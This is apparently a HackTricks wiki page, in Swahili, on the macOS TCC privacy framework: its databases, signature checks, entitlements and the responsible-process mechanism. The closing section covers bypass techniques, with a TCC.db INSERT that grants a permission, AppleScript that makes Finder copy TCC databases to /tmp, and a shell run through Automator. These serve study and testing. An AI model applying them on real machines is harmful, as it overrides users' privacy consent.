# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Taarifa za Msingi**

**TCC (Uwazi, Idhini, na Udhibiti)** ni itifaki ya usalama inayolenga kudhibiti ruhusa za programu. Jukumu lake kuu ni kulinda vipengele nyeti kama vile **huduma za eneo, anwani, picha, maikrofoni, kamera, ufikivu, na ufikiaji kamili wa diski**. Kwa kuhitaji idhini ya wazi ya mtumiaji kabla ya kuruhusu programu kufikia vipengele hivi, TCC huimarisha faragha na udhibiti wa watumiaji juu ya data zao.

Watumiaji hukutana na TCC programu zinapoomba ufikiaji wa vipengele vinavyolindwa. Hili huonekana kupitia kidokezo kinachowaruhusu watumiaji **kuidhinisha au kukataa ufikiaji**. Zaidi ya hayo, TCC huruhusu vitendo vya moja kwa moja vya mtumiaji, kama vile **kuburuta na kudondosha faili ndani ya programu**, ili kuruhusu ufikiaji wa faili mahususi, na hivyo kuhakikisha kuwa programu zinaweza kufikia tu kile kilichoruhusiwa waziwazi.

![Mfano wa kidokezo cha TCC](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC** hushughulikiwa na **daemon** iliyoko katika `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` na kusanidiwa katika `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` (ikisajili huduma ya mach `com.apple.tccd.system`).

Kuna **tccd ya hali ya mtumiaji** inayoendeshwa kwa kila mtumiaji aliyeingia, iliyofafanuliwa katika `/System/Library/LaunchAgents/com.apple.tccd.plist` na inayosajili huduma za mach `com.apple.tccd` na `com.apple.usernotifications.delegate.com.apple.tccd`.

Hapa unaweza kuona tccd inayoendeshwa kama mfumo na kama mtumiaji:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

Ruhusa **hurithiwa kutoka kwa programu mama**, na **ruhusa** **hufuatiliwa** kwa kuzingatia **Bundle ID** na **Developer ID**.

### <span class="translation-source-anchor" id="tcc-databases"></span>Hifadhidata za TCC

Ruhusa zilizotolewa au kukataliwa huhifadhiwa katika baadhi ya hifadhidata za TCC:

- Hifadhidata ya mfumo mzima katika **`/Library/Application Support/com.apple.TCC/TCC.db`** .
  - Hifadhidata hii **inalindwa na SIP**, kwa hivyo ni mbinu ya kupita SIP pekee inayoweza kuiandikia.
- Hifadhidata ya TCC ya mtumiaji **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** kwa ajili ya mapendeleo ya kila mtumiaji.
  - Hifadhidata hii inalindwa ili michakato yenye ruhusa za juu za TCC pekee, kama Full Disk Access, iweze kuiandikia (lakini hailindwi na SIP).

> [!WARNING]
> Hifadhidata zilizotajwa hapo juu pia **zinalindwa na TCC dhidi ya ufikiaji wa kusoma**. Kwa hivyo **hutaweza kusoma** hifadhidata ya TCC ya mtumiaji wako wa kawaida isipokuwa uisome kupitia mchakato wenye ruhusa za juu za TCC.
>
> Hata hivyo, kumbuka kwamba mchakato wenye ruhusa hizi za juu (kama **FDA** au **`kTCCServiceEndpointSecurityClient`**) utaweza kuiandikia hifadhidata ya TCC ya watumiaji

- Kuna hifadhidata ya **tatu** ya TCC katika **`/var/db/locationd/clients.plist`** ya kuonyesha wateja wanaoruhusiwa **kufikia huduma za eneo**.
- **`/Library/Application Support/com.apple.TCC/REG.db`** hurekodi njia za hifadhidata za TCC zilizosajiliwa. Hifadhidata ya mtumiaji iliyowekwa kwa makusudi inaweza kukataliwa isipokuwa iwe imesajiliwa; kujua njia hii pekee hakutoi ufikiaji wa hifadhidata yoyote kati ya hizo.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** ina maamuzi ya Privacy Preferences Policy Control (PPPC) yanayosimamiwa. Ikague programu inapokuwa na ruhusa inayosimamiwa ambayo haipo katika safu za kawaida za `access`.<sup>[[7]](#references)</sup>
- Faili inayolindwa na SIP **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`** (lakini inayoweza kusomwa na mtu yeyote) ni orodha ya programu zinazoruhusiwa zinazohitaji msamaha wa TCC.

> [!TIP]
> Hifadhidata ya TCC katika **iOS** iko katika **`/private/var/mobile/Library/TCC/TCC.db`**

> [!TIP]
> **UI ya kituo cha arifa** inaweza kufanya **mabadiliko katika hifadhidata ya TCC ya mfumo**:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Hata hivyo, watumiaji wanaweza **kuweka upya kanuni** kwa kutumia zana ya mstari wa amri **`tccutil`**; haina operesheni ya kufanya hoja iliyoelezwa kwenye nyaraka.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Kuhoji hifadhidata

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Kwa kukagua hifadhidata zote mbili, unaweza kuona ruhusa ambazo programu imeruhusiwa, imekataliwa, au haina (itaomba ruhusa hizo).

- **`service`** ni uwakilishi wa maandishi wa **ruhusa** ya TCC
- **`client`** ni **bundle ID** au **njia ya kufikia faili ya binary** yenye ruhusa hizo
- **`client_type`** huonyesha ikiwa ni Bundle Identifier(0) au njia kamili(1)

<details>

<summary>Jinsi ya kutekeleza ikiwa ni njia kamili</summary>

Fanya tu **`launctl load you_bin.plist`**, kwa kutumia plist kama hii:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** inaweza kuwa na thamani tofauti: denied(0), unknown(1), allowed(2), au limited(3).
- **`auth_reason`** inaweza kuwa na thamani zifuatazo: Error(1), User Consent(2), User Set(3), System Set(4), Service Policy(5), MDM Policy(6), Override Policy(7), Missing usage string(8), Prompt Timeout(9), Preflight Unknown(10), Entitled(11), App Type Policy(12)
- Sehemu ya **csreq** hutumika kuonyesha jinsi ya kuthibitisha faili ya binary itakayotekelezwa na kupewa ruhusa za TCC:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Kwa taarifa zaidi kuhusu **sehemu nyingine** za jedwali [**soma chapisho hili la blogu**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Unaweza pia kuangalia **ruhusa ambazo tayari zimetolewa** kwa programu katika `System Preferences --> Security & Privacy --> Privacy --> Files and Folders`.

> [!TIP]
> Watumiaji wanaweza **kuweka upya** kanuni kwa kutumia **`tccutil`**, lakini lazima wakague hifadhidata ili kubaini ruhusa zilizotolewa.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>Weka upya ruhusa za TCC

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Tambua ruhusa za mtumaji na mlengwa za Apple Events

Ruhusa ya Automation ni uamuzi wa **mtumaji-kwa-mlengwa**, si ruhusa ya kudhibiti kila programu. Ukiwa na ufikiaji wa hifadhidata ya mtumiaji, orodhesha jozi za mtumaji na mlengwa zilizoidhinishwa kabla ya kujaribu utaratibu wa [Apple Events](macos-apple-events.md) au wa Finder ulio hapa chini. `csreq` hutambulisha mtumaji na `indirect_object_code_identity` hutambulisha mlengwa; tambua maudhui ya blob yoyote isiyo null kwa kutumia mbinu ya `csreq` iliyoelezwa hapo juu.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>Ukaguzi wa Sahihi za TCC

**Hifadhidata** ya TCC huhifadhi **Bundle ID** ya programu, lakini pia **huhifadhi** **taarifa** kuhusu **sahihi** ili **kuhakikisha** kuwa programu inayoomba kutumia ruhusa ndiyo programu sahihi.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Kwa hiyo, programu nyingine zinazotumia jina na bundle ID ileile hazitaweza kutumia ruhusa ambazo zimepewa programu nyingine.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Entitlements na Ruhusa za TCC

Ruhusa inayotolewa na TCC haiondoi vikwazo vya **App Sandbox**. Programu ya kamera iliyo kwenye sandbox inahitaji `com.apple.security.device.camera`; Apple pia hutoa uwezo huu kwa programu za Hardened Runtime. Hakuna entitlement yoyote kati ya hizo inayoondoa hitaji la mtumiaji kutoa idhini kupitia kidirisha tofauti. Usichukulie entitlement ya sandbox kuwa sharti lisilo na ubaguzi kwa kila mchakato usio kwenye sandbox. Ombi linaposhindwa, kagua entitlements za faili inayotekelezwa na programu inayohusika.<sup>[[8]](#references)[[9]](#references)</sup>

Kumbuka kwamba entitlements ni faili za plist na ni sehemu ya code sig. Aidha, huwekewa hash ndani ya code sig kupitia special slots na zinaweza kukaguliwa kwenye kernel na msimbo wa kernel, au na msimbo wa user model kwa kutumia `csops(#169)` au `csops_audittoken(#170)`.

Hata hivyo, ili programu **zifikie** **folda fulani za mtumiaji**, kama vile `~/Desktop`, `~/Downloads` na `~/Documents`, **hazihitaji** kuwa na **entitlements zozote maalumu.** Mfumo utashughulikia ufikiaji kiotomatiki na **kumwomba mtumiaji idhini** inapohitajika.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Programu za Apple **hazitaonyesha vidirisha vya kuomba idhini**. Zina **haki zilizotolewa mapema** katika orodha yake ya **entitlements**, kumaanisha kwamba **hazitawahi kuonyesha kidirisha ibukizi**, **wala** hazitaonekana katika **hifadhidata zozote za TCC.** Kwa mfano:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Hii itazuia Calendar kumwomba mtumiaji ruhusa ya kufikia vikumbusho, kalenda na kitabu cha anwani.

> [!TIP]
> Mbali na baadhi ya nyaraka rasmi kuhusu entitlements, inawezekana pia kupata **taarifa za kuvutia zisizo rasmi kuhusu entitlements katika** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

Baadhi ya ruhusa za TCC ni: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... Hakuna orodha ya umma inayozifafanua zote, lakini unaweza kuangalia [**orodha hii ya zile zinazojulikana**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Maeneo nyeti yasiyolindwa

- $HOME (yenyewe)
- $HOME/.ssh, $HOME/.aws, n.k.
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Nia ya Mtumiaji / com.apple.macl

Kama ilivyotajwa awali, inawezekana **kuipa App ruhusa ya kufikia faili kwa kuiburuta\&kuiachia kwenye App hiyo**. Ruhusa hii haitabainishwa katika database yoyote ya TCC, bali itawekwa kama **sifa iliyopanuliwa** **ya faili**. Sifa hii **itahifadhi UUID** ya App iliyoruhusiwa:<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> Inashangaza kwamba sifa ya **`com.apple.macl`** inasimamiwa na **Sandbox**, si tccd.
>
> Pia kumbuka kwamba ukihamisha faili inayoruhusu UUID ya programu iliyo kwenye kompyuta yako kwenda kwenye kompyuta nyingine, haitatoa ruhusa ya kufikia programu hiyo, kwa sababu programu hiyo hiyo itakuwa na UID tofauti.

Sifa iliyopanuliwa ya `com.apple.macl` **haiwezi kufutwa** kama sifa nyingine zilizopanuliwa kwa sababu **inalindwa na SIP**. Hata hivyo, kama [**ilivyoelezwa katika chapisho hili**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), inawezekana kuizima kwa **kuibana faili kwa zip**, **kuifuta** na **kuifungua kutoka zip**.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>Utaratibu wa Mchakato Unaowajibika wa XNU

Katika macOS/iOS, utaratibu wa **mchakato unaowajibika** ni kipengele muhimu cha usalama kinachotumiwa na mfumo wa **TCC (Transparency, Consent, and Control)** na mifumo mingine ya usalama kufuatilia ni mchakato gani unaowajibika hatimaye kwa kitendo, hata kinapopitia misururu ya michakato tanzu.

TCC inapokagua ruhusa (kwa mfano, kamera, maikrofoni, eneo), si kila mara hukagua mchakato wa moja kwa moja unaotuma ombi. Badala yake, hukagua **mchakato unaowajibika** - kwa kawaida programu ya GUI iliyoanzisha kitendo, hata kama ombi lenyewe linatoka kwa mchakato msaidizi au daemon.

Ili kutambua programu ambayo ombi linahusishwa nayo, fuatilia ujumbe wa `AttributionChain` wa TCC huku ukianzisha operesheni inayolindwa. Hii ni ya kuaminika zaidi kuliko kumpa ruhusa faili tekelezi msaidizi kwa sababu tu ndiyo iliyopiga simu ya API. Linganisha utambulisho ulioonyeshwa na bundle ID au njia ya faili na sharti la saini katika safu husika ya `access` hasika.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Jinsi Mchakato Unaowajibika Unavyowekwa</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Sehemu za Muundo wa Mchakato

Kila mchakato katika XNU huhifadhi vitambulishi viwili muhimu vya UUID:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: UUID ya mchakato wenyewe (kutoka kwa amri ya upakiaji ya `LC_UUID` katika faili yake ya Mach-O)
- **`p_responsible_pid`**: PID ya mchakato unaowajibika
- **`p_responsible_uuid`**: UUID ya mchakato unaowajibika (hubaki hata baada ya mchakato huo kukoma)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Jinsi Mchakato Unaowajibika Unavyowekwa

1. **Wakati wa Kuunda Mchakato (Fork)**

Mchakato mpya unapoundwa kupitia `fork()` au `posix_spawn()`, mchakato unaowajibika hurithiwa kutoka kwa mchakato mzazi (syscall ya `exec()` hutumia tena muundo uliopo wa `proc`, kwa hivyo hatua hii hairudiwi hapo):

**Mahali**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Mambo Muhimu:**
- Michakato mtoto **hurithi** `p_responsible_pid` ya mchakato mzazi
- Hii huunda **mnyororo wa uwajibikaji** katika ngazi za michakato
- Mchakato unaowajibika kwa kawaida huelekeza kwenye programu asili ya GUI

2. **Kitendakazi Kikuu: `proc_set_responsible_pid()`**

**Mahali**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Kazi ya kitendakazi hiki:**
1. **Huweka PID ya mchakato unaowajibika** katika mchakato lengwa
2. **Hutafuta mchakato unaowajibika** kwa kutumia `proc_find()` (huongeza idadi ya marejeleo)
3. **Hunakili UUID** kutoka `p_uuid` ya mchakato unaowajibika hadi `p_responsible_uuid` ya mchakato lengwa
4. **Huachilia rejeleo** kwa kutumia `proc_rele()` (hupunguza idadi ya marejeleo)

3. **Kwa Nini Uhifadhi PID na UUID Zote Mbili?**

Mbinu ya kuhifadhi vyote viwili hutatua tatizo muhimu:

| Sehemu | Madhumuni | Tatizo | Suluhisho |
|-------|---------|---------|----------|
| `p_responsible_pid` | Kutafuta kwa haraka mchakato wa sasa | PID inaweza kutumika tena baada ya mchakato kusitishwa | Hutumika kutafuta mchakato unaoendelea |
| `p_responsible_uuid` | Utambulisho wa kudumu | Hubaki hata baada ya mchakato kusitishwa | Hutumika kwa ukaguzi wa usalama na ukaguzi wa kumbukumbu |

**Tatizo**: Ikiwa mchakato unaowajibika utasitishwa kabla ya mchakato mtoto, PID inaweza kutumika tena na kupewa mchakato tofauti kabisa.

**Suluhisho**: UUID haibadiliki na hutambulisha kwa namna ya kipekee binary mahususi iliyokuwa inawajibika, hata baada ya mchakato huo kusitishwa.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Mtiririko wa Uundaji wa Mchakato

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>Chanzo cha UUID: Amri ya Upakiaji ya LC_UUID

UUID iliyohifadhiwa katika `p_uuid` hutokana na **amri ya upakiaji ya `LC_UUID` ya faili tekelezi ya Mach-O**:

1. **Wakati wa ukompilishaji**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Wakati wa Utekelezaji**

**Mahali**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **Imehifadhiwa katika Muundo wa Mchakato**

**Mahali**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Mahali**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>Kupandisha Haki na Kukwepa TCC

### <span class="translation-source-anchor" id="insert-into-tcc"></span>Kuingiza kwenye TCC

Ikiwa wakati fulani utafanikiwa kupata ruhusa ya kuandika kwenye hifadhidata ya TCC, unaweza kutumia kitu kama kifuatacho kuongeza ingizo (ondoa maoni):

<details>

<summary>Mfano wa kuingiza kwenye TCC</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>Payload za TCC

Ikiwa umefanikiwa kuingia ndani ya programu yenye baadhi ya ruhusa za TCC, angalia ukurasa ufuatao wenye payload za TCC ili kuzitumia vibaya:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

Jifunze kuhusu Apple Events katika:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Automation (Finder) hadi FDA\*

Jina la TCC la ruhusa ya Automation ni: **`kTCCServiceAppleEvents`**\
Ruhusa hii mahususi ya TCC pia huonyesha **programu inayoweza kudhibitiwa** ndani ya hifadhidata ya TCC (kwa hivyo ruhusa hii hairuhusu kudhibiti kila kitu tu).

**Finder** ni programu ambayo **daima ina FDA** (hata ikiwa haionekani kwenye kiolesura cha mtumiaji), kwa hivyo ikiwa una ruhusa za **Automation** juu yake, unaweza kutumia vibaya ruhusa zake ili **kuifanya itekeleze baadhi ya vitendo**.\
Katika hali hii, programu yako ingehitaji ruhusa ya **`kTCCServiceAppleEvents`** juu ya **`com.apple.Finder`**.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Mbinu moja ya kuandika iliyoripotiwa, wakati njia ya Automation ya kufikia Finder inapatikana, ni kuifanya Finder **ibadilishe jina la saraka ya mtumiaji `com.apple.TCC`**. Kisha hifadhidata iliyo chini ya njia yenye jina lililobadilishwa ilinakiliwa kwenye saraka ya muda, ikarekebishwa huko, ikanukuliwa kurudishwa, na jina la saraka likarejeshwa. Safu mpya ya `kTCCServiceAppleEvents` lazima itambulishe **vyote viwili**, faili ya binary inayotuma ombi na Finder, ikijumuisha mahitaji yao ya msimbo; kumpa ruhusa mtumaji bila utambulisho wa mlengwa si sawa. Mbinu hii inategemea njia ya faili, kwa hiyo ithibitishe kwenye toleo lengwa la macOS badala ya kudhani kwamba Automation ya Finder pekee inaruhusu uandikaji wowote kwenye hifadhidata.<sup>[[11]](#references)</sup>

> [!WARNING]
> Ukiwa na ruhusa hii utaweza **kuiomba Finder ifikie folda zinazozuiliwa na TCC** na ikupe faili hizo, lakini kadiri nijuavyo **hutaweza kuifanya Finder itekeleze msimbo wowote** ili kutumia kikamilifu ufikiaji wake wa FDA.
>
> Kwa hiyo, hutaweza kutumia uwezo wote wa FDA.

Hili ndilo dirisha la ombi la ruhusa la TCC la kupata haki za Automation juu ya Finder:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> Kumbuka kwamba kwa sababu programu ya **Automator** ina ruhusa ya TCC ya **`kTCCServiceAppleEvents`**, inaweza **kudhibiti programu yoyote**, kama Finder. Kwa hiyo, ukiwa na ruhusa ya kudhibiti Automator, unaweza pia kudhibiti **Finder** kwa msimbo kama ulio hapa chini:

<details>

<summary>Pata shell ndani ya Automator</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

